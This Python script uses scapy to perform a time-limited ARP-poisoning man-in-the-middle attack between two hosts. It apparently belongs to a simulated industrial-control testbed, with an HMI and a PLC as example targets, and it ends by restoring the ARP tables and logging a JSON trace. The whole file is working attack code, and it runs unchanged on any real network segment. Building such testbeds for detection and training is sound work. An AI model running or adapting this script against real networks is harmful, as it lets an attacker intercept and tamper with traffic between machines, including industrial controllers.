#!/usr/bin/env python3
"""Bounded man-in-the-middle FROM THE ATTACKER CONTAINER, by ARP poisoning.

SIMULATED containerized testbed, same bridge as the targets, internal zone without Internet access.
"""
from __future__ import annotations

import argparse
import json
import os
import sys
import time
from datetime import datetime, timezone

from scapy.all import ARP, Ether, get_if_hwaddr, sendp, srp, conf


def trace(**kw) -> None:
    kw = {"ts": datetime.now(timezone.utc).isoformat(timespec="milliseconds")
          .replace("+00:00", "Z"), "poste": "atk", **kw}
    print(json.dumps(kw, ensure_ascii=False), flush=True)


def mac_of(ip: str, iface: str, timeout: float = 3) -> str | None:
    """Resolves the MAC address of an IP with an ARP request."""
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), iface=iface,
                 timeout=timeout, retry=2, verbose=0)
    for _, r in ans:
        return r.hwsrc
    return None


def tell(target_ip: str, target_mac: str, est_ip: str, est_mac: str, iface: str) -> None:
    """Sends `cible` an ARP reply "est_ip is at est_mac" (op=2, is-at)."""
    pkt = Ether(dst=target_mac, src=est_mac) / ARP(op=2, psrc=est_ip, hwsrc=est_mac,
                                                  pdst=target_ip, hwdst=target_mac)
    sendp(pkt, iface=iface, verbose=0)


def main() -> None:
    a = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    a.add_argument("--a", required=True, help="hôte A du banc (ex. HMI 172.30.20.21)")
    a.add_argument("--b", required=True, help="hôte B du banc (ex. PLC-2 172.30.20.12)")
    a.add_argument("--duree", type=float, default=60.0, help="durée bornée, en secondes")
    a.add_argument("--iface", default=os.environ.get("ATK_IFACE", "eth0"))
    a.add_argument("--intervalle", type=float, default=2.0, help="période de ré-empoisonnement")
    o = a.parse_args()

    conf.verb = 0
    atk_mac = get_if_hwaddr(o.iface)
    mac_a, mac_b = mac_of(o.a, o.iface), mac_of(o.b, o.iface)
    if not mac_a or not mac_b:
        trace(action="homme_du_milieu", host_a=o.a, host_b=o.b, resultat="echec_resolution",
              detail=f"mac_a={mac_a} mac_b={mac_b}")
        sys.exit(3)

    end = time.monotonic() + o.duree
    rounds = 0
    while time.monotonic() < end:
        tell(o.a, mac_a, o.b, atk_mac, o.iface)
        tell(o.b, mac_b, o.a, atk_mac, o.iface)
        rounds += 1
        time.sleep(o.intervalle)

    for _ in range(5):
        tell(o.a, mac_a, o.b, mac_b, o.iface)
        tell(o.b, mac_b, o.a, mac_a, o.iface)
        time.sleep(0.3)

    trace(action="homme_du_milieu", host_a=o.a, host_b=o.b, mac_atk=atk_mac,
          mac_a=mac_a, mac_b=mac_b, rounds=rounds, duration_s=o.duree,
          source="hote_non_autorise", resultat="ok")


if __name__ == "__main__":
    main()
